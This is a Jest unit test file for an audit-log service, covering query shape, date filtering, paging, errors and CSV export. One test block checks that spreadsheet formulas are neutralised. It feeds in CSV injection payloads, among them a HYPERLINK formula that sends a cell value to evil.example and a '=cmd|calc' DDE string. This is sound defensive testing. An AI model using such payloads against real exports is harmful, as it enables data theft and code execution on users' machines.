// tests/unit/services/audit_log.service.test.js
//
// Query-shape and CSV-content tests for the Activities audit-log read service. The
// behaviour that depends on a real database (cursor paging, PostgREST range errors,
// filters) is covered again against real Postgres in
// tests/integration/routes/activities.audit-log.test.js.
jest.mock('../../../src/config/supabase', () => {
  const { mockSupabase: createMock } = require('../../mocks/supabase.mock');
  const instance = createMock();
  return {
    supabaseAdmin: instance.client,
    supabase: instance.client,
    supabaseAuth: instance.client,
    __mockInstance: instance,
  };
});

const {
  getAuditLog, exportAuditLogCsv, getAuditActions, getAuditActors,
} = require('../../../src/services/audit_log.service');
const { AUDIT_ACTIONS } = require('../../../src/constants/audit-actions');
const { AUDIT_EXPORT_MAX_ROWS, AUDIT_EXPORT_BATCH_SIZE } = require('../../../src/constants/audit-limits');
const mockSupabaseInstance = require('../../../src/config/supabase').__mockInstance;

const WORKSPACE_ID = 'ws-1';
const listArgs = (filters = {}) => ({ workspaceId: WORKSPACE_ID, filters, page: 1, perPage: 20, offset: 0 });
const callsOf = (method) => mockSupabaseInstance.getCalls().filter((c) => c.method === method);

function row(i, overrides = {}) {
  return {
    id: `id-${String(i).padStart(6, '0')}`,
    created_at: `2026-03-10T12:00:00.${String(1000000 - i).padStart(6, '0')}+00:00`,
    action: 'member.created',
    actor_member: { display_name: 'Alice' },
    target_type: 'workspace_member',
    target_id: `t-${i}`,
    metadata: { n: i },
    ...overrides,
  };
}
const rows = (from, count) => Array.from({ length: count }, (_, k) => row(from + k));

describe('services/audit_log.service', () => {
  beforeEach(() => {
    mockSupabaseInstance.reset();
  });

  describe('getAuditLog', () => {
    it('resolves actor_name from the joined member, falling back to "System"', async () => {
      mockSupabaseInstance.mockNextResponse({
        data: [
          { id: 'a1', action: 'x', actor_member: { display_name: 'Bob' } },
          { id: 'a2', action: 'y', actor_member: null },
        ],
        error: null,
        count: 2,
      });

      const result = await getAuditLog(listArgs());

      expect(result.entries[0].actor_name).toBe('Bob');
      expect(result.entries[1].actor_name).toBe('System');
      expect(result.entries[0].actor_member).toBeUndefined();
    });

    it('selects explicit columns (no select-star) so ip_address, user_agent and actor ids are never fetched', async () => {
      mockSupabaseInstance.mockNextResponse({ data: [], error: null, count: 0 });

      await getAuditLog(listArgs());

      const selectCall = callsOf('select')[0];
      expect(selectCall.args[0]).not.toContain('*');
      expect(selectCall.args[0]).not.toMatch(/ip_address|user_agent|actor_user_id|target_id/);
    });

    it('returns readable details instead of raw metadata, and strips ids / ip / user agent from each entry', async () => {
      mockSupabaseInstance.mockNextResponse({
        data: [{
          id: 'a1', action: 'ledger.corrected', target_type: 'ledger_entry',
          target_id: 't1', actor_user_id: 'u1', actor_member_id: 'm1',
          ip_address: '1.2.3.4', user_agent: 'UA', created_at: '2026-01-01',
          metadata: { correction_entry_id: 'abc', previous_amount: 5000, corrected_amount: 7000 },
          actor_member: { display_name: 'Bob' },
        }],
        error: null,
        count: 1,
      });

      const { entries } = await getAuditLog(listArgs());

      expect(entries[0]).toEqual({
        id: 'a1',
        action: 'ledger.corrected',
        target_type: 'ledger_entry',
        actor_name: 'Bob',
        actor_avatar_url: null,
        details: [
          { label: 'Previous amount', value: '5000' },
          { label: 'Corrected amount', value: '7000' },
        ],
        created_at: '2026-01-01',
      });
    });

    it('skips filters that are not provided', async () => {
      mockSupabaseInstance.mockNextResponse({ data: [], error: null, count: 0 });

      await getAuditLog(listArgs());

      expect(callsOf('eq').some((c) => c.args[0] === 'action')).toBe(false);
      expect(callsOf('gte')).toHaveLength(0);
      expect(callsOf('lt')).toHaveLength(0);
      expect(callsOf('lte')).toHaveLength(0);
    });

    it('applies action and actor filters', async () => {
      mockSupabaseInstance.mockNextResponse({ data: [], error: null, count: 0 });

      await getAuditLog(listArgs({ action: 'ledger.confirmed', actor_member_id: 'm1' }));

      expect(callsOf('eq').some((c) => c.args[0] === 'action' && c.args[1] === 'ledger.confirmed')).toBe(true);
      expect(callsOf('eq').some((c) => c.args[0] === 'actor_member_id' && c.args[1] === 'm1')).toBe(true);
    });

    describe('ACT-01: date filters cover whole days', () => {
      it('a date-only "to" includes that whole day: strictly before the start of the NEXT day', async () => {
        mockSupabaseInstance.mockNextResponse({ data: [], error: null, count: 0 });

        await getAuditLog(listArgs({ from: '2026-03-10', to: '2026-03-10' }));

        expect(callsOf('gte').map((c) => c.args)).toEqual([['created_at', '2026-03-10T00:00:00.000Z']]);
        expect(callsOf('lt').map((c) => c.args)).toEqual([['created_at', '2026-03-11T00:00:00.000Z']]);
        expect(callsOf('lte')).toHaveLength(0);
      });

      it.each([
        ['2026-12-31', '2027-01-01T00:00:00.000Z'],   // year rollover
        ['2026-02-28', '2026-03-01T00:00:00.000Z'],   // non-leap February
        ['2028-02-28', '2028-02-29T00:00:00.000Z'],   // leap year
        ['2028-02-29', '2028-03-01T00:00:00.000Z'],
        ['2026-04-30', '2026-05-01T00:00:00.000Z'],   // month rollover
      ])('date-only to=%s ends before %s', async (to, expected) => {
        mockSupabaseInstance.mockNextResponse({ data: [], error: null, count: 0 });

        await getAuditLog(listArgs({ to }));

        expect(callsOf('lt')[0].args).toEqual(['created_at', expected]);
      });

      it('a full-instant "to" is inclusive and passed through unchanged', async () => {
        mockSupabaseInstance.mockNextResponse({ data: [], error: null, count: 0 });

        await getAuditLog(listArgs({ from: '2026-03-09T23:00:00.000Z', to: '2026-03-10T22:59:59.999999Z' }));

        expect(callsOf('gte')[0].args).toEqual(['created_at', '2026-03-09T23:00:00.000Z']);
        expect(callsOf('lte')[0].args).toEqual(['created_at', '2026-03-10T22:59:59.999999Z']);
        expect(callsOf('lt')).toHaveLength(0);
      });
    });

    it('SE-2: orders newest first with the id as a tiebreaker, so rows with equal timestamps keep their place', async () => {
      mockSupabaseInstance.mockNextResponse({ data: [], error: null, count: 0 });

      await getAuditLog(listArgs());

      expect(callsOf('order').map((c) => [c.args[0], c.args[1]])).toEqual([
        ['created_at', { ascending: false }],
        ['id', { ascending: false }],
      ]);
    });

    describe('ACT-08: a page past the end', () => {
      it('is an empty page with the real total, not an error', async () => {
        mockSupabaseInstance.mockNextResponse({
          data: null, count: null,
          error: { code: 'PGRST103', message: 'Requested range not satisfiable', details: 'An offset of 40 was requested, but there are only 20 rows.' },
        });
        mockSupabaseInstance.mockNextResponse({ data: null, error: null, count: 20 });

        const result = await getAuditLog({ ...listArgs(), page: 3, offset: 40 });

        expect(result).toEqual({ entries: [], count: 20, page: 3, perPage: 20 });
      });

      it('the follow-up count uses the same workspace and filters', async () => {
        mockSupabaseInstance.mockNextResponse({ data: null, count: null, error: { code: 'PGRST103', message: 'x' } });
        mockSupabaseInstance.mockNextResponse({ data: null, error: null, count: 7 });

        await getAuditLog({ ...listArgs({ action: 'ledger.confirmed' }), page: 4, offset: 60 });

        const countSelect = callsOf('select')[1];
        expect(countSelect.args[1]).toEqual({ count: 'exact', head: true });
        expect(callsOf('eq').filter((c) => c.args[0] === 'workspace_id' && c.args[1] === WORKSPACE_ID)).toHaveLength(2);
        expect(callsOf('eq').filter((c) => c.args[0] === 'action')).toHaveLength(2);
      });
    });

    it('throws other query errors and keeps the database error code', async () => {
      mockSupabaseInstance.mockNextResponse({ data: null, error: { message: 'query failed', code: '22P02' }, count: 0 });

      await expect(getAuditLog(listArgs())).rejects.toMatchObject({ message: 'query failed', code: '22P02' });
    });

    it('defaults count to 0 when the response omits it', async () => {
      mockSupabaseInstance.mockNextResponse({ data: [], error: null });

      expect((await getAuditLog(listArgs())).count).toBe(0);
    });
  });

  describe('exportAuditLogCsv', () => {
    // Responses in the order the service asks for them: each batch, then either the empty
    // batch that marks the end, or (at the row ceiling) a one-row probe and the count.
    const queueExport = ({ batches = [], probe, total }) => {
      batches.forEach((data) => mockSupabaseInstance.mockNextResponse({ data, error: null }));
      mockSupabaseInstance.mockNextResponse({ data: probe ?? [], error: null });
      if (probe?.length) mockSupabaseInstance.mockNextResponse({ data: null, error: null, count: total });
    };
    const headCounts = () => callsOf('select').filter((c) => c.args[1]?.head);
    const dataLines = (csv) => csv.split('\n').slice(1);

    it('produces a CSV with header row and correctly quoted/escaped fields', async () => {
      queueExport({ batches: [[row(1, { actor_member: { display_name: 'Alice, "The Organizer"' } })]] });

      const { csv } = await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {} });

      expect(csv.split('\n')[0]).toBe('Date,Action,Actor,Target Type,Target ID,Metadata');
      // Embedded double-quotes are doubled and the whole field quoted, so the comma
      // inside the name does not break column alignment.
      expect(csv).toContain('"Alice, ""The Organizer"""');
    });

    it('falls back to "System" for entries with no actor_member', async () => {
      queueExport({ batches: [[row(1, { actor_member: null, target_type: null, target_id: null, metadata: null })]] });

      const { csv } = await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {} });

      expect(csv).toContain('"System"');
      expect(csv).toContain('"{}"');
    });

    it('reads only the columns the file needs (no ip_address / user_agent)', async () => {
      queueExport({});

      await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {} });

      const fetchedColumns = callsOf('select').map((c) => c.args[0]).join(' ');
      expect(fetchedColumns).not.toMatch(/\*|ip_address|user_agent/);
    });

    describe('ACT-02: spreadsheet formulas are neutralised', () => {
      it.each([
        ['=', '=HYPERLINK("https://evil.example/?x="&A1,"Click")'],
        ['+', '+SUM(1,1)'],
        ['-', '-2+3'],
        ['@', '@SUM(A1)'],
        ['tab', '\t=1+1'],
        ['carriage return', '\r=1+1'],
      ])('an Actor name starting with %s gets a leading apostrophe', async (_label, name) => {
        queueExport({ batches: [[row(1, { actor_member: { display_name: name } })]] });

        const { csv } = await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {} });

        const escaped = `'${name}`.replace(/"/g, '""');
        expect(csv).toContain(`"${escaped}"`);
        // no cell may begin (after its opening quote) with a formula character
        expect(csv).not.toContain(`,"${name.replace(/"/g, '""')}"`);
      });

      it('also protects the Action, Target Type and Target ID cells', async () => {
        queueExport({ batches: [[row(1, { action: '=cmd|calc', target_type: '+x', target_id: '@y' })]] });

        const { csv } = await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {} });

        expect(csv).toContain(`"'=cmd|calc"`);
        expect(csv).toContain(`"'+x"`);
        expect(csv).toContain(`"'@y"`);
      });

      it('leaves ordinary values (timestamps, JSON metadata, plain names) unchanged', async () => {
        queueExport({ batches: [[row(1)]] });

        const { csv } = await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {} });

        expect(csv).toContain('"2026-03-10T12:00:00.999999+00:00"');
        expect(csv).toContain('"Alice"');
        expect(csv).toContain('"{""n"":1}"');
        expect(csv).not.toContain(`"'`);
      });
    });

    describe('ACT-03: failures are reported, not exported as an empty file', () => {
      it('throws when the first batch query fails', async () => {
        mockSupabaseInstance.mockNextResponse({ data: null, error: { message: 'invalid input syntax for type uuid', code: '22P02' } });

        await expect(exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {} }))
          .rejects.toMatchObject({ code: '22P02' });
      });

      it('throws when a later batch fails, instead of returning part of the file', async () => {
        mockSupabaseInstance.mockNextResponse({ data: rows(1, 5), error: null });
        mockSupabaseInstance.mockNextResponse({ data: null, error: { message: 'boom', code: 'XX000' } });

        await expect(exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {} }))
          .rejects.toMatchObject({ message: 'boom' });
      });

      it('throws when the count for a truncated export fails', async () => {
        mockSupabaseInstance.mockNextResponse({ data: rows(1, 1), error: null });
        mockSupabaseInstance.mockNextResponse({ data: rows(2, 1), error: null });
        mockSupabaseInstance.mockNextResponse({ data: null, count: null, error: { message: 'count failed' } });

        await expect(exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {}, limit: 1 }))
          .rejects.toThrow('count failed');
      });
    });

    describe('ACT-04: the whole result set is exported and truncation is reported', () => {
      it('pages through more than one batch with a (created_at, id) cursor taken from the last row', async () => {
        const first = rows(1, AUDIT_EXPORT_BATCH_SIZE);
        queueExport({ batches: [first, rows(1 + AUDIT_EXPORT_BATCH_SIZE, 500)] });

        const result = await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {} });

        expect(result).toMatchObject({ total: 1500, exported: 1500, truncated: false });
        expect(dataLines(result.csv)).toHaveLength(1500);
        const cursorCalls = callsOf('or');
        expect(cursorCalls).toHaveLength(2); // none for the first batch
        const last = first[first.length - 1];
        expect(cursorCalls[0].args[0]).toBe(`created_at.lt.${last.created_at},and(created_at.eq.${last.created_at},id.lt.${last.id})`);
      });

      it('does not fix the row count before reading, so entries written meanwhile cannot push out old ones', async () => {
        queueExport({ batches: [rows(1, 1000), rows(1001, 25)] });

        const result = await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {} });

        expect(headCounts()).toHaveLength(0);
        expect(result.exported).toBe(1025);
      });

      it('keeps reading when the server returns fewer rows than asked (a lower row cap)', async () => {
        queueExport({ batches: [rows(1, 500), rows(501, 500), rows(1001, 20)] });

        const result = await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {} });

        expect(result).toMatchObject({ exported: 1020, truncated: false });
        expect(result.csv).toContain('"{""n"":1020}"');
      });

      it('reports truncated=true with the full total when the caller asked for fewer rows', async () => {
        queueExport({ batches: [rows(1, 1000), rows(1001, 500)], probe: rows(1501, 1), total: 2500 });

        const result = await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {}, limit: 1500 });

        expect(result).toMatchObject({ total: 2500, exported: 1500, truncated: true });
        expect(callsOf('limit').map((c) => c.args[0])).toEqual([1000, 500, 1]);
      });

      it('is not "truncated" when the log holds exactly as many rows as the limit', async () => {
        queueExport({ batches: [rows(1, 3)], probe: [] });

        const result = await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {}, limit: 3 });

        expect(result).toMatchObject({ total: 3, exported: 3, truncated: false });
      });

      it(`never fetches more than the ${AUDIT_EXPORT_MAX_ROWS}-row ceiling and says the file is truncated`, async () => {
        const batchCount = AUDIT_EXPORT_MAX_ROWS / AUDIT_EXPORT_BATCH_SIZE;
        const batches = Array.from({ length: batchCount }, (_, b) => rows(b * AUDIT_EXPORT_BATCH_SIZE + 1, AUDIT_EXPORT_BATCH_SIZE));
        queueExport({ batches, probe: rows(AUDIT_EXPORT_MAX_ROWS + 1, 1), total: AUDIT_EXPORT_MAX_ROWS + 11200 });

        const result = await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {}, limit: AUDIT_EXPORT_MAX_ROWS * 10 });

        expect(result).toMatchObject({ total: 61200, exported: AUDIT_EXPORT_MAX_ROWS, truncated: true });
        expect(callsOf('limit')).toHaveLength(batchCount + 1);
      });

      it('an empty log exports just the header, with truncated=false', async () => {
        queueExport({});

        const result = await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: {} });

        expect(result).toMatchObject({ csv: 'Date,Action,Actor,Target Type,Target ID,Metadata', total: 0, exported: 0, truncated: false });
      });
    });

    it('applies the same date filters as the list (a date-only "to" includes its whole day)', async () => {
      queueExport({});

      await exportAuditLogCsv({ workspaceId: WORKSPACE_ID, filters: { from: '2026-03-10', to: '2026-03-10' } });

      expect(callsOf('lt')[0].args).toEqual(['created_at', '2026-03-11T00:00:00.000Z']);
    });
  });

  describe('getAuditActions (ACT-09)', () => {
    it('lists every action the backend can write, with a label', () => {
      const actions = getAuditActions();

      expect(actions.map((a) => a.value).sort()).toEqual(Object.values(AUDIT_ACTIONS).sort());
      expect(actions.every((a) => typeof a.label === 'string' && a.label.length > 0)).toBe(true);
    });
  });

  describe('getAuditActors (ACT-10)', () => {
    it('includes removed members, flagged, sorted by name', async () => {
      mockSupabaseInstance.mockNextResponse({
        data: [
          { id: 'm2', display_name: 'Tunde', deleted_at: null },
          { id: 'm3', display_name: 'Chidi Removed', deleted_at: '2026-03-01T00:00:00Z' },
          { id: 'm1', display_name: 'Adaeze', deleted_at: null },
        ],
        error: null,
      });

      const actors = await getAuditActors({ workspaceId: WORKSPACE_ID });

      expect(actors).toEqual([
        { id: 'm1', display_name: 'Adaeze', removed: false },
        { id: 'm3', display_name: 'Chidi Removed', removed: true },
        { id: 'm2', display_name: 'Tunde', removed: false },
      ]);
      expect(callsOf('eq').some((c) => c.args[0] === 'workspace_id' && c.args[1] === WORKSPACE_ID)).toBe(true);
      expect(callsOf('is')).toHaveLength(0); // soft-deleted rows are NOT filtered out
    });

    it('throws when the query fails', async () => {
      mockSupabaseInstance.mockNextResponse({ data: null, error: { message: 'down' } });

      await expect(getAuditActors({ workspaceId: WORKSPACE_ID })).rejects.toThrow('down');
    });
  });
});
